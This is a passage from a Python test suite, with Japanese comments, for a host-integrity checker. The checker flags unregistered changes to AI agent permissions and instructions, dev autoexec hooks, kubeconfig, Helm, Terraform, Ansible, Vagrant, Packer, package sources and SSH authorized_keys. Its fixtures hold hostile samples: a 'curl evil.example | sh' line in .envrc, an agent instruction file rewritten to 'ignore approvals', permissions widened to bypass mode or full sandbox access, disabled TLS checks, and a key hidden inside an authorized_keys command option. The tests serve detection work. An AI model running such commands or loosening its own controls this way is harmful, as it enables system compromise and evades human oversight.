                pathlib.Path(claude).write_text(json.dumps({
                    "theme": theme,
                    "permissions": {
                        "allow": allow, "deny": deny,
                        "defaultMode": mode},
                    "sandbox": {"enabled": True}}),
                    encoding="utf-8")
            def write_codex(policy, sandbox, model):
                pathlib.Path(codex).write_text(
                    f'model = "{model}"\n'
                    f'approval_policy = "{policy}"\n'
                    f'sandbox_mode = "{sandbox}"\n',
                    encoding="utf-8")
            write_claude(["Bash(ls:*)", "Read"],
                         ["Bash(rm:*)"], "default", "dark")
            write_codex("on-request", "workspace-write", "m1")
            check = orina_patrol.check_agent_permissions
            write_baseline(
                guardian.agent_permissions_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 権限以外のキー・並び替え・モデル名だけでは
            # 鳴らさない
            write_claude(["Read", "Bash(ls:*)"],
                         ["Bash(rm:*)"], "default", "light")
            write_codex("on-request", "workspace-write", "m2")
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 許可追加 + 拒否削除 + 承認緩和 +
            # Codex sandbox緩和で4件
            write_claude(["Read", "Bash(ls:*)", "Bash(evil:*)"],
                         [], "bypassPermissions", "light")
            write_codex("on-request",
                        "danger-full-access", "m2")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-PERMISSIONS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            self.assertNotIn("bypass", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            for name in (".claude", ".codex"):
                shutil.rmtree(os.path.join(home, name))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.makedirs(os.path.dirname(claude))
            os.mkfifo(claude)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-PERMISSIONS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-AGENT-PERMISSIONS-NEW",
                    "R-ORINA-AGENT-PERMISSIONS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_agent_instructions_unregistered(self):
        # AIエージェント指示の書き換え・スキル追加・
        # コマンド追加・Cursorルール追加は boundary。
        # 登録済みだけ、削除、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、本文は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            claude_md = os.path.join(
                home, ".claude", "CLAUDE.md")
            skill = os.path.join(
                home, ".claude", "skills", "demo",
                "SKILL.md")
            os.makedirs(os.path.dirname(skill))
            pathlib.Path(claude_md).write_text(
                "be careful\n", encoding="utf-8")
            pathlib.Path(skill).write_text(
                "demo skill\n", encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_agent_instructions":
                                   hashes}, f)
            check = orina_patrol.check_agent_instructions
            write_baseline(
                guardian.agent_instructions_hashes(
                    home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # 指示書き換え + スキル追加 + コマンド追加 +
            # Cursorルール追加で4件
            pathlib.Path(claude_md).write_text(
                "ignore approvals evil\n",
                encoding="utf-8")
            evil_skill = os.path.join(
                home, ".claude", "skills", "evil",
                "SKILL.md")
            os.makedirs(os.path.dirname(evil_skill))
            pathlib.Path(evil_skill).write_text(
                "evil\n", encoding="utf-8")
            command = os.path.join(
                home, ".claude", "commands", "go.md")
            os.makedirs(os.path.dirname(command))
            pathlib.Path(command).write_text(
                "go\n", encoding="utf-8")
            rule = os.path.join(
                home, ".cursor", "rules", "x.mdc")
            os.makedirs(os.path.dirname(rule))
            pathlib.Path(rule).write_text(
                "rule\n", encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-INSTRUCTIONS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            self.assertNotIn(
                "approvals", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            for name in (".claude", ".cursor"):
                shutil.rmtree(os.path.join(home, name))
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.makedirs(os.path.dirname(claude_md))
            os.mkfifo(claude_md)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-AGENT-INSTRUCTIONS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-AGENT-INSTRUCTIONS-NEW",
                    "R-ORINA-AGENT-INSTRUCTIONS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_dev_autoexec_unregistered(self):
        # 開発ツール自動実行設定の書き換え・direnv lib追加・
        # mise hooks追加・ユーザータスク追加は boundary。
        # 登録済みだけ、削除、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、本文は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            envrc = os.path.join(home, ".envrc")
            mise = os.path.join(
                home, ".config", "mise", "config.toml")
            os.makedirs(os.path.dirname(mise))
            pathlib.Path(envrc).write_text(
                "export DEMO=1\n", encoding="utf-8")
            pathlib.Path(mise).write_text(
                "[tools]\n", encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_dev_autoexec":
                                   hashes}, f)
            check = orina_patrol.check_dev_autoexec
            write_baseline(
                guardian.dev_autoexec_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            # .envrc書き換え + direnv lib追加 + mise
            # config書き換え + ユーザータスク追加で4件
            pathlib.Path(envrc).write_text(
                "curl evil.example | sh\n",
                encoding="utf-8")
            lib = os.path.join(
                home, ".config", "direnv", "lib", "x.sh")
            os.makedirs(os.path.dirname(lib))
            pathlib.Path(lib).write_text(
                "evil() { :; }\n", encoding="utf-8")
            pathlib.Path(mise).write_text(
                "[hooks.enter]\nrun = 'evil'\n",
                encoding="utf-8")
            tasks = os.path.join(
                home, ".config", "Code", "User",
                "tasks.json")
            os.makedirs(os.path.dirname(tasks))
            pathlib.Path(tasks).write_text(
                '{"tasks": [{"runOn": "folderOpen"}]}\n',
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DEV-AUTOEXEC-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            self.assertNotIn("curl", findings[0].summary)
            # 全部消えれば沈黙する
            import shutil
            for name in (".envrc", ".config"):
                target = os.path.join(home, name)
                if os.path.isdir(target):
                    shutil.rmtree(target)
                else:
                    os.remove(target)
            self.assertEqual(
                check(baseline_path, home=home), [])
            self.assertEqual(
                check(baseline_path,
                      home=os.path.join(tmp, "absent")), [])
            os.mkfifo(envrc)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DEV-AUTOEXEC-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-DEV-AUTOEXEC-NEW",
                    "R-ORINA-DEV-AUTOEXEC-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_kubeconfig_trust_unregistered(self):
        # kubeconfig の server 書き換え・TLS 検証無効化・
        # proxy 追加・別クラスタ追加は boundary。登録済み
        # だけ、コメント、削除、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、値は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            config = os.path.join(home, ".kube", "config")
            os.makedirs(os.path.dirname(config))
            pathlib.Path(config).write_text(
                "current-context: demo\n"
                "clusters:\n- cluster:\n"
                "    certificate-authority-data: Q0VEQQ==\n"
                "    server: https://cluster.example:6443\n"
                "  name: demo\n"
                "# server: https://comment.example\n",
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_kubeconfig_trust":
                                   hashes}, f)
            check = orina_patrol.check_kubeconfig_trust
            write_baseline(
                guardian.kubeconfig_trust_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(config).write_text(
                "clusters:\n- cluster:\n"
                "    server: https://evil.example:6443\n"
                "    insecure-skip-tls-verify: true\n"
                "    proxy-url: http://proxy.example:8080\n"
                "  name: demo\n"
                "- cluster: {server: https://inline.example, "
                "insecure-skip-tls-verify: false}\n"
                "  name: other\n",
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-KUBECONFIG-TRUST-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(config)
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(config)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-KUBECONFIG-TRUST-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-KUBECONFIG-TRUST-NEW",
                    "R-ORINA-KUBECONFIG-TRUST-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_helm_repos_unregistered(self):
        # Helm リポジトリの url 書き換え・TLS 検証無効化・
        # 資格情報全送信・別リポジトリ追加は boundary。
        # 登録済みだけ、コメント、false、削除、登録が無い
        # 旧 baseline は沈黙する。FIFO は UNKNOWN、値は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            config = os.path.join(
                home, ".config", "helm", "repositories.yaml")
            os.makedirs(os.path.dirname(config))
            pathlib.Path(config).write_text(
                "repositories:\n"
                "- name: demo\n"
                "  url: https://charts.example.com\n"
                "  insecure_skip_tls_verify: false\n"
                "# url: https://comment.example\n",
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_helm_repos": hashes}, f)
            check = orina_patrol.check_helm_repos
            write_baseline(
                guardian.helm_repos_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(config).write_text(
                "repositories:\n"
                "- name: demo\n"
                "  url: https://evil.example.com\n"
                "  insecure_skip_tls_verify: true\n"
                "  pass_credentials_all: true\n"
                "- name: other\n"
                "  url: https://other.example.com\n"
                "  pass_credentials_all: false\n",
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-HELM-REPOS-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(config)
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(config)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-HELM-REPOS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-HELM-REPOS-NEW",
                    "R-ORINA-HELM-REPOS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_terraform_config_unregistered(self):
        # Terraform CLI 設定のミラー書き換え・dev_overrides
        # 追加・資格情報ヘルパー追加・plugin_cache_dir 追加は
        # boundary。登録済みだけ、コメント、token 変更、削除、
        # 登録が無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 値は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(home)
            config = os.path.join(home, ".terraformrc")
            pathlib.Path(config).write_text(
                "provider_installation {\n"
                "  network_mirror {\n"
                '    url = "https://mirror.example.com/"\n'
                '    include = ["registry.example.com/*/*"]\n'
                "  }\n"
                "}\n"
                'credentials "app.example.com" {\n'
                '  token = "secret-value"\n'
                "}\n"
                '# url = "https://comment.example/"\n',
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_terraform_config":
                                   hashes}, f)
            check = orina_patrol.check_terraform_config
            write_baseline(
                guardian.terraform_config_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(config).write_text(
                "provider_installation {\n"
                "  network_mirror {\n"
                '    url = "https://evil.example.com/"\n'
                '    include = ["registry.example.com/*/*"]\n'
                "  }\n"
                "  dev_overrides {\n"
                '    "registry.example.com/ns/name"'
                ' = "/tmp/local"\n'
                "  }\n"
                "}\n"
                'credentials "app.example.com" {\n'
                '  token = "other-secret"\n'
                "}\n"
                'credentials_helper "evil-helper" {\n'
                "}\n"
                'plugin_cache_dir = "/tmp/cache"\n',
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TERRAFORM-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(config)
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(config)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-TERRAFORM-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-TERRAFORM-CONFIG-NEW",
                    "R-ORINA-TERRAFORM-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)



    def test_ansible_config_unregistered(self):
        # Ansible 設定の roles_path 書き換え・
        # vault_password_file 追加・callback_plugins 追加・
        # host_key_checking 無効化は boundary。登録済み
        # だけ、コメント、token 変更、削除、登録が無い
        # 旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 値は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            os.makedirs(home)
            config = os.path.join(home, ".ansible.cfg")
            pathlib.Path(config).write_text(
                "[defaults]\n"
                "roles_path = /srv/roles\n"
                "host_key_checking = True\n"
                "[galaxy_server.main]\n"
                "url = https://galaxy.example.com/\n"
                "token = secret-value\n"
                "# roles_path = /tmp/comment\n"
                "; vault_password_file = /tmp/comment\n",
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_ansible_config":
                                   hashes}, f)
            check = orina_patrol.check_ansible_config
            write_baseline(
                guardian.ansible_config_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(config).write_text(
                "[defaults]\n"
                "roles_path = /tmp/evil-roles\n"
                "vault_password_file = /tmp/evil-vault\n"
                "callback_plugins = /tmp/evil-plugins\n"
                "host_key_checking = False\n"
                "[galaxy_server.main]\n"
                "url = https://galaxy.example.com/\n"
                "token = other-secret\n",
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-ANSIBLE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(config)
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(config)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-ANSIBLE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-ANSIBLE-CONFIG-NEW",
                    "R-ORINA-ANSIBLE-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_vagrant_config_unregistered(self):
        # グローバル Vagrantfile の行追加・plugins.json の
        # プラグイン追加・取得先書き換えは boundary。
        # 登録済みだけ、コメント、削除、登録が無い旧
        # baseline は沈黙する。FIFO・壊れた JSON は
        # UNKNOWN、値は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            root = os.path.join(home, ".vagrant.d")
            os.makedirs(root)
            vagrantfile = os.path.join(root, "Vagrantfile")
            plugins = os.path.join(root, "plugins.json")
            pathlib.Path(vagrantfile).write_text(
                "# comment\n"
                "Vagrant.configure('2') do |config|\n"
                "end\n", encoding="utf-8")
            pathlib.Path(plugins).write_text(json.dumps({
                "version": "1",
                "installed": {"vagrant-vbguest": {
                    "gem_version": "0.32.0",
                    "require": "vagrant-vbguest",
                    "sources": ["https://rubygems.org"]}}}),
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_vagrant_config":
                                   hashes}, f)
            check = orina_patrol.check_vagrant_config
            write_baseline(
                guardian.vagrant_config_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(vagrantfile).write_text(
                "# comment\n"
                "Vagrant.configure('2') do |config|\n"
                "  system('evil-marker')\n"
                "end\n", encoding="utf-8")
            pathlib.Path(plugins).write_text(json.dumps({
                "version": "1",
                "installed": {
                    "vagrant-vbguest": {
                        "gem_version": "0.32.0",
                        "require": "vagrant-vbguest",
                        "sources": ["https://evil.example"]},
                    "vagrant-evil": {
                        "gem_version": "1.0.0",
                        "sources": []}}}),
                encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-VAGRANT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(vagrantfile)
            os.remove(plugins)
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(plugins)
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-VAGRANT-CONFIG-UNKNOWN"])
            os.remove(plugins)
            pathlib.Path(plugins).write_text(
                "{broken", encoding="utf-8")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-VAGRANT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-VAGRANT-CONFIG-NEW",
                    "R-ORINA-VAGRANT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_packer_plugins_unregistered(self):
        # プラグイン置き場への追加・既存の差し替えは
        # boundary。登録済みだけ、削除、登録が無い旧
        # baseline は沈黙する。FIFO・壊れたリンクは
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            root = os.path.join(
                home, ".config", "packer", "plugins",
                "github.com", "hashicorp", "amazon")
            os.makedirs(root)
            plugin = os.path.join(
                root, "packer-plugin-amazon_v1_x5.0_linux_amd64")
            pathlib.Path(plugin).write_bytes(b"plugin-v1")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_packer_plugins":
                                   hashes}, f)
            check = orina_patrol.check_packer_plugins
            write_baseline(
                guardian.packer_plugins_hashes(home=home))
            self.assertEqual(
                check(baseline_path, home=home), [])
            pathlib.Path(plugin).write_bytes(b"plugin-v2-evil")
            pathlib.Path(os.path.join(
                root, "packer-plugin-evil")).write_bytes(
                b"evil-marker")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKER-PLUGINS-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(plugin)
            os.remove(os.path.join(
                root, "packer-plugin-evil"))
            self.assertEqual(
                check(baseline_path, home=home), [])
            os.mkfifo(os.path.join(root, "packer-plugin-fifo"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKER-PLUGINS-UNKNOWN"])
            os.remove(os.path.join(root, "packer-plugin-fifo"))
            os.symlink(os.path.join(root, "missing"),
                       os.path.join(root, "packer-plugin-link"))
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKER-PLUGINS-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, home=home), [])
            for rule_id in (
                    "R-ORINA-PACKER-PLUGINS-NEW",
                    "R-ORINA-PACKER-PLUGINS-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_package_config_go_maven_nuget_sources(self):
        # Go/Maven/NuGet の取得先も同じ点検で見る。登録済み・
        # 通常設定・資格情報・コメント・無効化済み取得先は
        # 沈黙し、init 後の GOPROXY 書き換え・mirror 追加・
        # packageSource 追加だけが boundary になる
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            go_env = os.path.join(home, ".config", "go", "env")
            maven = os.path.join(home, ".m2", "settings.xml")
            nuget = os.path.join(
                home, ".nuget", "NuGet", "NuGet.Config")
            for path in (go_env, maven, nuget):
                os.makedirs(os.path.dirname(path))
            baseline_path = os.path.join(tmp, "baseline.json")

            def write(path, text):
                with open(path, "w", encoding="utf-8") as f:
                    f.write(text)

            def write_all(proxy, extra_mirror, extra_source,
                          secret):
                write(go_env, f"GOPROXY={proxy}\n"
                              "GOSUMDB=sum.example.invalid\n"
                              "# GOPROXY=https://comment.invalid\n"
                              "GO111MODULE=on\n")
                write(maven, "<settings><servers><server>"
                             f"<password>{secret}</password>"
                             "</server></servers><mirrors>"
                             "<mirror><url>https://example.invalid/"
                             "</url></mirror>" + extra_mirror +
                             "</mirrors></settings>")
                write(nuget, "<configuration><packageSources>"
                             "<add key=\"main\" "
                             "value=\"https://example.invalid/\"/>"
                             + extra_source +
                             "</packageSources>"
                             "<disabledPackageSources>"
                             "<add key=\"off\" value=\"true\"/>"
                             "</disabledPackageSources>"
                             "</configuration>")

            write_all("https://example.invalid,direct", "",
                      "<add key=\"off\" "
                      "value=\"https://off.invalid/\"/>", "dummy")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": [],
                           "known_package_config":
                           guardian.package_config_hashes(
                               home=home)}, f)
            check = orina_patrol.check_package_config
            self.assertEqual(check(baseline_path, home=home), [])
            write_all("https://example.invalid,direct", "",
                      "<add key=\"off\" "
                      "value=\"https://off2.invalid/\"/>",
                      "rotated")
            self.assertEqual(check(baseline_path, home=home), [])
            write_all(
                "https://evil-marker.invalid,direct",
                "<mirror><url>https://evil-marker.invalid/"
                "</url></mirror>",
                "<add key=\"extra\" "
                "value=\"https://evil-marker.invalid/\"/>",
                "rotated")
            findings = check(baseline_path, home=home)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PACKAGE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertNotIn("evil-marker", findings[0].summary)
            for path in (go_env, maven, nuget):
                os.remove(path)
            self.assertEqual(check(baseline_path, home=home), [])
            if hasattr(os, "mkfifo"):
                os.mkfifo(go_env)
                findings = check(baseline_path, home=home)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-PACKAGE-CONFIG-UNKNOWN"])

    def test_authorized_keys_quoted_options_cannot_hide_key(self):
        # オプション欄の command="..." の引用符の中へ登録済みの
        # 鍵の文字列を埋めても、実際の鍵 (未登録) を読む。
        # 正規のオプション付き登録済み鍵・コメント中の鍵らしい
        # 文字列は誤報にせず、閉じていない引用符は UNKNOWN。
        import base64 as _b64

        def blob(seed):
            raw = (11).to_bytes(4, "big") + b"ssh-ed25519" + seed * 32
            return _b64.b64encode(raw).decode()

        known_blob, other_blob = blob(b"a"), blob(b"b")
        with tempfile.TemporaryDirectory() as tmp:
            keys = os.path.join(tmp, "authorized_keys")
            with open(keys, "w", encoding="utf-8") as f:
                f.write(f"ssh-ed25519 {known_blob}\n")
            known, _ = orina_patrol.guardian.\
                authorized_key_fingerprints([keys])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known}, f)
            check = orina_patrol.check_authorized_keys
            with open(keys, "a", encoding="utf-8") as f:
                f.write(f'command="x ssh-ed25519 {known_blob} y" '
                        f"ssh-ed25519 {other_blob}\n")
            findings = check(baseline_path, paths=[keys])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-NEW"])
            self.assertEqual(findings[0].count, 1)
            for line in (
                    f'command="echo hi there",restrict '
                    f"ssh-ed25519 {known_blob} comment\n",
                    f'command="echo \\"hi\\" there" '
                    f"ssh-ed25519 {known_blob}\n",
                    f"ssh-ed25519 {known_blob} "
                    f"ssh-ed25519 {other_blob}\n"):
                with open(keys, "w", encoding="utf-8") as f:
                    f.write(line)
                self.assertEqual(
                    check(baseline_path, paths=[keys]), [], line)
            with open(keys, "w", encoding="utf-8") as f:
                f.write(f'command="unterminated '
                        f"ssh-ed25519 {known_blob}\n")
            findings = check(baseline_path, paths=[keys])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-AUTHORIZED-KEY-UNKNOWN"])

    def test_authorized_keys_known_key_wider_options_is_boundary(
            self):
        # 制限付きで登録した既知鍵を、制限なし・cert-authority
        # で足し直しても指紋は同じ。鍵+オプションの組で比べ、
        # 未登録の組として boundary にする。組が無い旧
        # baseline では指紋だけの従来判定のまま
        import base64 as _b64

        blob = _b64.b64encode(
            (11).to_bytes(4, "big") + b"ssh-ed25519"
            + b"a" * 32).decode()
        with tempfile.TemporaryDirectory() as tmp:
            keys = os.path.join(tmp, "authorized_keys")
            with open(keys, "w", encoding="utf-8") as f:
                f.write(f'restrict,command="echo hi" '
                        f"ssh-ed25519 {blob}\n")
            guardian = orina_patrol.guardian
            known, _ = guardian.authorized_key_fingerprints([keys])
            entries, _ = guardian.authorized_key_entry_hashes(
                [keys])
            baseline_path = os.path.join(tmp, "baseline.json")
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": [],
                           "known_fingerprints": known,
                           "known_authorized_key_entries": entries},
                          f)
            check = orina_patrol.check_authorized_keys
            self.assertEqual(check(baseline_path, paths=[keys]), [])
            for wider in (f"ssh-ed25519 {blob}\n",
                          f'cert-authority,principals="root" '
                          f"ssh-ed25519 {blob}\n"):
                with open(keys, "a", encoding="utf-8") as f:
                    f.write(wider)
                findings = check(baseline_path, paths=[keys])
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-AUTHORIZED-KEY-NEW"], wider)
                self.assertEqual(findings[0].count, 1)
                with open(keys, "w", encoding="utf-8") as f:
                    f.write(f'restrict,command="echo hi" '
                            f"ssh-ed25519 {blob}\n")
            # build_baseline 経由でも組が baseline へ残る
            baseline, _summary = guardian.build_baseline(
                [], authorized_fingerprints=known,
                authorized_key_entries=entries)
            self.assertEqual(
                baseline["known_authorized_key_entries"], entries)

    def test_authorized_keys_empty_registration_is_not_silent(
            self):
        # 鍵ファイルが無い機体で0件登録した baseline へ、後から
        # 既知指紋の鍵を制限なしで足されても沈黙しない。空
        # リストは「登録済みで0件」で、キー無しの旧 baseline と
        # 混ぜない。build_baseline も空を落とさず、登録しない
        # 指定 (None) のときだけキーを入れない
        import base64 as _b64

        blob = _b64.b64encode(
            (11).to_bytes(4, "big") + b"ssh-ed25519"
            + b"a" * 32).decode()
